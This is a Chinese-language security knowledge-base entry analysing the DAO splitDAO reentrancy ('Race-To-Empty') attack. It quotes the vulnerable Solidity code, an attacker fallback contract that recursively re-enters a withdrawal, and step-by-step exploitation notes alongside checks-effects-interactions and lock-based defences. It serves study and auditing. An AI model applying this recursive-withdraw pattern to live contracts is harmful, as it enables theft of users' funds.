---
id: blockchain-solidity-dao-splitdao-reentrancy-race-to-empty
title: Solidity 重入：splitDAO 在 balances/totalSupply/paidOut 更新前经 payOut 的 call.value 递归重入，Race-To-Empty 反复转出子 DAO 资产
type: scenario
domain: blockchain
path: blockchain/solidity
technique: solidity-splitdao-reentrancy-race-to-empty
tags:
- blockchain
- solidity
- reentrancy
- dao
- fallback
- call-value
- race-to-empty
- evm
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:05:28+08:00'
  notes: 已对照原文与 3 张图核对：splitDAO 打款在前、balances/totalSupply/paidOut 后置更新，withdrawRewardFor→payOut 的 call.value 递归，send 2300 gas 与 call 差异均一致；原文为源码级分析未给出完整攻击交易，PoC 为文中片段未复跑
url: /docs/blockchain/solidity/blockchain-solidity-dao-splitdao-reentrancy-race-to-empty/
draft: false
kb_aliases:
- DAO 重入攻击
- splitDAO 重入
- Race-To-Empty
- withdrawRewardFor payOut 递归
- Solidity fallback 重入
- call.value 递归提款
- checks-effects-interactions 违反
---

## 一句话结论

DAO 的 `splitDAO` 在扣减 `balances[msg.sender]`、`totalSupply`、`paidOut[msg.sender]` 之前，先按未更新的余额计算 `fundsToBeMoved` 并调用 `newDAO.createTokenProxy.value(fundsToBeMoved)(msg.sender)` 转出资产，随后经 `withdrawRewardFor()` → `payOut()` 里的 `_recipient.call.value(_amount)()`（转发全部剩余 gas）把控制权交给攻击合约；攻击合约在 fallback（无名字的默认函数）里再次调用 `splitDAO`，同一份余额被反复计算、反复打款，直到逼近区块 gas 上限——即 Race-To-Empty。

## 原理

- **重入窗口**：`call.value()` 属于底层调用，会把剩余 gas 全部转发给接收方合约并执行其 fallback 函数；如果被调函数的状态更新（清零余额、扣 totalSupply、记 paidOut）排在外部调用之后，重入时读到的仍是旧状态。
- **简化的 withdrawBalance 模型**：
  ```solidity
  function withdrawBalance() {
      amountToWithdraw = userBalances[msg.sender];
      if (!(msg.sender.call.value(amountToWithdraw)())) { throw; }
      userBalances[msg.sender] = 0;   // 清零在转账之后
  }
  ```
  攻击合约 fallback 再次调用 `withdrawBalance()`，第二次进入时 `userBalances[msg.sender]` 还没被清零 → 重复支付；反复递归就是 Race-To-Empty。
- **DAO 真实源码的 splitDAO 路径**：
  ```solidity
  uint fundsToBeMoved = (balances[msg.sender] * p.splitData[0].splitBalance) / p.splitData[0].totalSupply;
  if (p.splitData[0].newDAO.createTokenProxy.value(fundsToBeMoved)(msg.sender) == false) throw;
  ...
  Transfer(msg.sender, 0, balances[msg.sender]);
  withdrawRewardFor(msg.sender);                 // 内部 payOut 会 call.value 到 msg.sender
  totalSupply -= balances[msg.sender];           // 以下三行都在外部调用之后
  balances[msg.sender] = 0;
  paidOut[msg.sender] = 0;
  return true;
  ```
  `p.splitData[0]` 是 proposal 的固定属性（splitBalance、totalSupply 在攻击期间不变），而 `balances[msg.sender]` 与 `totalSupply` 因函数顺序未被更新 → 每次重入 `fundsToBeMoved` 相同，资产被反复从 parent DAO 送到 child DAO。
- **递归触发点 payOut**：
  ```solidity
  function payOut(address _recipient, uint _amount) returns (bool) {
      ...
      if (_recipient.call.value(_amount)()) { PayOut(_recipient, _amount); return true; }
      ...
  }
  ```
  `withdrawRewardFor` 中 `paidOut[_account] += reward` 也写在 `payOut` 之后，重入时会重复计算奖励；最关键的 `_recipient.call.value(_amount)()` 默认用尽当前可用 gas 并触发攻击合约 fallback。
- **send 与 call.value 的 gas 差异**：`recipient.send()` 只给 fallback 2300 gas（只能做极少计算，基本挡掉复杂重入）；`recipient.call.value(...)` 转发全部剩余 gas（callcode、delegatecall 同理）。等价安全写法是 `recipient.call.gas(0).value(...)`。DAO 用的正是 `call.value`。
- **fallback 函数**：Solidity 合约有且仅有一个无名函数，无参数无返回值；调用时匹配不到任何函数（或收到不带数据的 ETH）时执行。攻击者部署的合约用 fallback 递归调用 `splitDAO`，并用 `times`/`attackModeIsOn` 之类的开关控制递归层数，在接近 Block Gas Limit 时收尾。
- **收尾**：递归到 gas 上限附近时停止自我调用，执行后续逻辑，把 DAO 资产转移到另一个受控账户，利用完后再转回；事件中约 360 万 ETH 被转移。

## 触发条件

- 目标合约用原生币 `call.value()`/`call{value:}` 转账，且余额/totalSupply/paidOut 等状态更新排在外部调用之后（违反 checks-effects-interactions）。
- 攻击者是合约账户（有 fallback/receive 才能在收款回调中重入；EOA 不行），并能调用触发路径（DAO 中需持有 token、发起 split proposal）。
- 转账使用转发全部 gas 的 `call`（不是 2300 gas 的 `send`/`transfer`），且没有 `nonReentrant` 锁。
- 被重入函数依赖的全局/提案参数在递归期间不变（DAO 的 `p.splitData[0]` 固定），使重复计算成立。

## 利用步骤

1. 准备：持有目标合约的代币/份额，发起 split（splitDAO）提案，记录 `splitData`（newDAO、splitBalance、totalSupply）。
2. 部署攻击合约，在 fallback 中实现递归：若处于攻击模式则再次调用 `splitDAO`（用 `times` 开关防止无限栈）；合约同时接收 ETH（payable fallback）。
3. 触发 `splitDAO`：`createTokenProxy.value(fundsToBeMoved)` 转出第一笔；继续执行到 `withdrawRewardFor` → `payOut` → `_recipient.call.value(_amount)()` 时回调攻击合约 fallback。
4. fallback 再次进入 `splitDAO`：此时 `balances[msg.sender]`、`totalSupply`、`paidOut` 都还没更新，`fundsToBeMoved` 与上次相同 → 第二次 `createTokenProxy` 转账；如此循环，直到接近 Block Gas Limit 时关闭递归。
5. 递归结束时更新余额、完成收尾，把到手的 DAO 资产转到另一个受控账户（文中叙述利用完再转回）。
6. 对照检查：`balances` 清零应在 `call.value` 之前；`paidOut` 也应在 `payOut` 之前累加。

## PoC

```solidity
// 简化的可重入提款（先转账、后清零）
function withdrawBalance() {
    amountToWithdraw = userBalances[msg.sender];
    if (!(msg.sender.call.value(amountToWithdraw)())) { throw; }
    userBalances[msg.sender] = 0;
}

// 攻击合约的 fallback（无名默认函数）递归重入
function () {
    vulnerableContract v;
    uint times;
    if (times == 0 && attackModeIsOn) {
        times = 1;
        v.withdrawBalance();
    } else { times = 0; }
}
```

```solidity
// DAO splitDAO 中的关键顺序：打款在前，扣 totalSupply/balances/paidOut 在后
uint fundsToBeMoved = (balances[msg.sender] * p.splitData[0].splitBalance) / p.splitData[0].totalSupply;
if (p.splitData[0].newDAO.createTokenProxy.value(fundsToBeMoved)(msg.sender) == false) throw;

Transfer(msg.sender, 0, balances[msg.sender]);
withdrawRewardFor(msg.sender);   // payOut -> _recipient.call.value(_amount)() -> 攻击者 fallback
totalSupply -= balances[msg.sender];
balances[msg.sender] = 0;
paidOut[msg.sender] = 0;
```

（原文为源码级分析，未给出完整攻击交易；上述片段为文中给出的漏洞与攻击合约核心代码，未在本机链上复跑。）

## 变体与关联

- **同函数递归 vs 跨函数重入**：DAO 是同一笔 splitDAO 流程经 payOut 重入；也可在 withdraw/transfer/奖励领取等共享同一余额状态的多个函数间重入。
- **关联**：[[blockchain-solidity-reentrancy-withdraw-call-before-zero-drain]]（withdraw 先 call 后清零的基础重入）、[[blockchain-solidity-reentrancy-double-decrement-underflow-flag]]（重入 + 余额递减下溢）、[[blockchain-solidity-cross-function-readonly-reentrancy-lock-bypass-stale-state]]（跨函数/只读重入绕过锁）、[[blockchain-solidity-unchecked-send-call-return-value-state-advance-withdraw-drain]]（send/call.value 返回值未检查）。
- **gas 维度**：`send`/`transfer` 2300 gas 限制可挡住复杂重入；`call.value.gas(0)` 才是等价写法；`callcode`/`delegatecall` 同样转发全部 gas。
- **边界**：采用 checks-effects-interactions、`nonReentrant`、或单纯用 `transfer` 的合约不易重入；EVM 调用深度上限（1024）与 gas 限制会终止递归。

## 检测与防御

- **修复顺序（checks-effects-interactions）**：先更新状态再外部调用，例如：
  ```solidity
  function withdrawBalance() {
      amountToWithdraw = userBalances[msg.sender];
      userBalances[msg.sender] = 0;
      if (amountToWithdraw > 0) {
          if (!(msg.sender.call.value(amountToWithdraw)())) { throw; }
      }
  }
  ```
- **加锁**：OpenZeppelin `ReentrancyGuard` 的 `nonReentrant`；所有共享状态的入口统一加锁。
- **转账方式**：理解 send 与 call 的 gas 机制差异；优先 `call` + 手动 CEI，或改用“提款模式（pull payment）”让收款方自己发起提款，减少打款逻辑与业务逻辑耦合。
- **其他**：判断外部调用结果、去掉/限制循环以防 gas 限制型攻击；用最小 gas 授权。
- **审计/检测**：搜索 `call.value`/`call{value:}` 与其后的状态写入（余额、totalSupply、paidOut）；链上监控同一交易内对同一合约的递归调用深度异常、余额在单笔交易内被大量转出。
